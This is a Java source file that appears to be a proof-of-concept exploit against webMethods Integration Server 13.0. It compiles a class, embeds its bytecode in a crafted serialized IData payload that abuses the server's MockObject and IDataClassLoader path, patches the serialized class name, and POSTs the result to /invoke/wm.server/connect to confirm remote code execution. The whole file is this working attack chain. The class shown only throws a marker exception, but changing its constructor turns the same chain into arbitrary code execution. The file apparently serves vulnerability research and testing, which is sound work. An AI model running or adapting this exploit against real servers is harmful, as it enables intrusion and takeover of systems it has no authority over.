import com.wm.data.*;
import com.wm.util.coder.IDataBinCoder;
import com.wm.util.coder.IDataCodable;

import java.io.*;
import java.net.*;
import java.nio.file.*;
import java.util.*;

/**
 * Fixed payload generator — lets IDataBinCoder handle ALL encoding end-to-end.
 * No hand-crafted bytes. Uses a thin IDataCodable stub so the coder writes
 * DT_IDATCODABLE(com.wm.ps.serviceMock.MockObject) correctly.
 *
 * Compile:
 *   javac -cp "C:\webmethods\Designer_workspace\common\lib\wm-isclient.jar" GenPayload2.java
 *
 * Run:
 *   java -cp ".;C:\webmethods\Designer_workspace\common\lib\wm-isclient.jar" GenPayload2 ^
 *        http://gwm01.dev.fyre.ibm.com:1155
 */
public class GenPayload2 {

    static final String CLASS_NAME = "WmPwn";

    // ── Step 1: compile a fresh WmPwn.class via javac ────────────────────────

    static byte[] compilePayloadClass() throws Exception {
        Path tmpDir = Files.createTempDirectory("genpayload2");
        Path src = tmpDir.resolve(CLASS_NAME + ".java");

        // No static{} — static initializers that throw cause ExceptionInInitializerError
        // which gets swallowed by IDataClassLoader's catch(Throwable).
        // Constructor-only: RuntimeException propagates directly out of newInstance()
        // and surfaces in the IS HTTP error response as proof of execution.
        String source =
            "public class " + CLASS_NAME + " {\n" +
            "    public " + CLASS_NAME + "() {\n" +
            "        throw new RuntimeException(\"RCE_FIRED_BY_WMPWN\");\n" +
            "    }\n" +
            "}\n";

        Files.writeString(src, source);
        System.out.println("[*] Source written to: " + src);

        Process javac = new ProcessBuilder("javac", src.toString())
            .redirectErrorStream(true).start();
        String out = new String(javac.getInputStream().readAllBytes());
        int rc = javac.waitFor();
        if (rc != 0) throw new RuntimeException("javac failed:\n" + out);
        System.out.println("[*] javac OK");

        Path classFile = tmpDir.resolve(CLASS_NAME + ".class");
        byte[] bytes = Files.readAllBytes(classFile);
        Files.copy(classFile, Path.of(CLASS_NAME + ".class"), StandardCopyOption.REPLACE_EXISTING);
        System.out.println("[*] Compiled " + CLASS_NAME + ".class (" + bytes.length + " bytes)");
        return bytes;
    }

    // ── Step 2: build payload ─────────────────────────────────────────────────
    // IS 13.0 IDataBinCoder encodes strings >255 chars using an extended type
    // tag (0x00 0x0E) that IDataUtil.getString() on the server cannot read back
    // in nested IData contexts — it sees 0x00 as DT_NULL and returns null.
    // Fix: call coder.setVersion(VERSION_3_5) to force legacy 0x84 long-string
    // encoding which the IS 13.0 server decoder handles correctly.

    // VERSION_3_5 = 1, VERSION_4_0 = 2 — verified via javap on IDataBinCoder.class
    static final int VERSION_3_5 = 1;

    static byte[] buildPayload(byte[] classBytes) throws Exception {
        String b64 = Base64.getEncoder().encodeToString(classBytes);
        System.out.println("[*] Base64 length: " + b64.length() + " chars");

        // innerIData — class name pointer + base64 bytecode
        // IDataClassLoader reads: getString(cursor, "_mainMockDataFactoryClasssname") → class name
        //                         getString(cursor, className)                         → base64 bytes
        IData innerIData = IDataFactory.create();
        IDataCursor ic = innerIData.getCursor();
        IDataUtil.put(ic, "_mainMockDataFactoryClasssname", CLASS_NAME);
        IDataUtil.put(ic, CLASS_NAME, b64);
        ic.destroy();

        // mockObjectState — what MockObject.setIData() receives
        // KEY_TYPE=3 → case object: → getDataFactory() → IDataClassLoader
        //           → defineClass(WmPwn.class bytes) → newInstance() → static{} FIRES
        IData mockObjectState = IDataFactory.create();
        IDataCursor mc = mockObjectState.getCursor();
        IDataUtil.put(mc, "KEY_TYPE", "3");
        IDataUtil.put(mc, "KEY_IDATA", innerIData);
        mc.destroy();

        IData topLevel = IDataFactory.create();
        IDataCursor tc = topLevel.getCursor();
        IDataUtil.put(tc, "payload", new MockObjectWrapper(mockObjectState));
        tc.destroy();

        // Force VERSION_3_5 encoding → uses 0x84 <u4 len> for long strings
        // instead of the IS 13.0 0x00 0x0E extended type that breaks on server
        IDataBinCoder coder = new IDataBinCoder();
        coder.setVersion(VERSION_3_5);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        coder.encode(bos, topLevel);
        byte[] payload = bos.toByteArray();
        System.out.println("[*] Payload size: " + payload.length + " bytes");
        return payload;
    }

    // ── MockObjectWrapper: IDataCodable whose class name IS MockObject ────────
    // IDataBinCoder writes getClass().getName() into the DT_IDATCODABLE frame.
    // We can't literally be MockObject (it's on the server), so we patch the
    // class name into the encoded bytes after the fact — one targeted replace.

    static byte[] patchClassName(byte[] payload) {
        // IDataBinCoder encodes the class name as UTF-16BE preceded by a length byte.
        // Our stub class name in the bytes will be "GenPayload2$MockObjectWrapper".
        // We need to replace that with "com.wm.ps.serviceMock.MockObject".
        String wrong  = "GenPayload2$MockObjectWrapper";  // 28 chars
        String correct = "com.wm.ps.serviceMock.MockObject"; // 32 chars
        byte[] wrongUtf16  = toUtf16BE(wrong);
        byte[] correctUtf16 = toUtf16BE(correct);

        int idx = indexOf(payload, wrongUtf16);
        if (idx < 0) {
            System.out.println("[!] WARN: stub class name not found in payload — check class name");
            return payload;
        }

        // Replace length byte and class name bytes
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        // Everything before the length byte (idx-2 if using 04 <u2len> format, or idx-1 for u1)
        // IDataBinCoder uses: 04 <u1:charCount> <UTF16BE> for short names
        // wrong is 28 chars → length byte = 0x1C; correct is 32 chars → 0x20
        int lenByteIdx = idx - 1; // the byte just before the UTF16BE data is the char count
        out.write(payload, 0, lenByteIdx);
        out.write(correct.length());          // new length byte (32 = 0x20)
        out.write(correctUtf16, 0, correctUtf16.length);
        int afterWrong = idx + wrongUtf16.length;
        out.write(payload, afterWrong, payload.length - afterWrong);

        byte[] patched = out.toByteArray();
        System.out.println("[*] Patched class name: '" + wrong + "' → '" + correct + "'");
        return patched;
    }

    static byte[] toUtf16BE(String s) {
        try { return s.getBytes("UTF-16BE"); } catch (Exception e) { throw new RuntimeException(e); }
    }

    static int indexOf(byte[] haystack, byte[] needle) {
        outer:
        for (int i = 0; i <= haystack.length - needle.length; i++) {
            for (int j = 0; j < needle.length; j++)
                if (haystack[i+j] != needle[j]) continue outer;
            return i;
        }
        return -1;
    }

    // ── Step 3: POST to IS ────────────────────────────────────────────────────

    static void post(String baseUrl, byte[] payload) throws Exception {
        Files.write(Path.of("payload2.bin"), payload);
        System.out.println("[*] Saved payload2.bin");

        URL url = new URL(baseUrl + "/invoke/wm.server/connect");
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setRequestProperty("Content-Type", "application/x-wmidatabin");
        conn.setRequestProperty("Content-Length", String.valueOf(payload.length));
        conn.setConnectTimeout(10000);
        conn.setReadTimeout(20000);
        try (OutputStream os = conn.getOutputStream()) { os.write(payload); }

        int status = conn.getResponseCode();
        System.out.println("[*] HTTP " + status);
        InputStream is = (status >= 400) ? conn.getErrorStream() : conn.getInputStream();
        byte[] resp = (is != null) ? is.readAllBytes() : new byte[0];
        System.out.println("[*] Response: " + resp.length + " bytes");
        Files.write(Path.of("response2.bin"), resp);
        System.out.println("[*] Saved response2.bin");

        // Decode UTF-16BE response for readable text
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i + 1 < resp.length; i += 2) {
            int hi = resp[i] & 0xFF, lo = resp[i+1] & 0xFF;
            if (hi == 0 && lo >= 32 && lo < 127) sb.append((char) lo);
            else sb.append('.');
        }
        String text = sb.toString();

        System.out.println("\n[*] ── Response text ──────────────────────────────");
        System.out.println(text.replaceAll("\\.{4,}", " "));
        System.out.println("[*] ───────────────────────────────────────────────\n");

        if (text.contains("RCE_FIRED")) {
            int idx = text.indexOf("RCE_FIRED");
            System.out.println("    \u2705 CONSTRUCTOR RAN: " +
                text.substring(idx, Math.min(idx + 120, text.length())));
            if (text.contains("FIRED"))
                System.out.println("    \u2705\u2705 RCE FULLY CONFIRMED — static{} executed on server JVM");
        } else if (text.contains(CLASS_NAME)) {
            System.out.println("    ✅ Class '" + CLASS_NAME + "' loaded (defineClass worked)");
            System.out.println("    ❌ RCE_FIRED not seen — newInstance() may not have run");
        } else {
            System.out.println("    ❌ No markers found — check response2.bin");
        }
    }

    // ── Inner class (named, not anonymous) so class name is predictable ───────

    static class MockObjectWrapper implements IDataCodable {
        private final IData state;
        MockObjectWrapper(IData state) { this.state = state; }
        @Override public IData getIData()        { return state; }
        @Override public void  setIData(IData d) { }
    }

    // ── Main ──────────────────────────────────────────────────────────────────

    public static void main(String[] args) throws Exception {
        String target = (args.length > 0) ? args[0] : "http://gwm01.dev.fyre.ibm.com:1155";
        System.out.println("[*] Target: " + target);

        byte[] classBytes = compilePayloadClass();
        byte[] payload    = buildPayload(classBytes);
        byte[] patched    = patchClassName(payload);

        System.out.println("[*] POST → " + target + "/invoke/wm.server/connect");
        post(target, patched);
    }
}
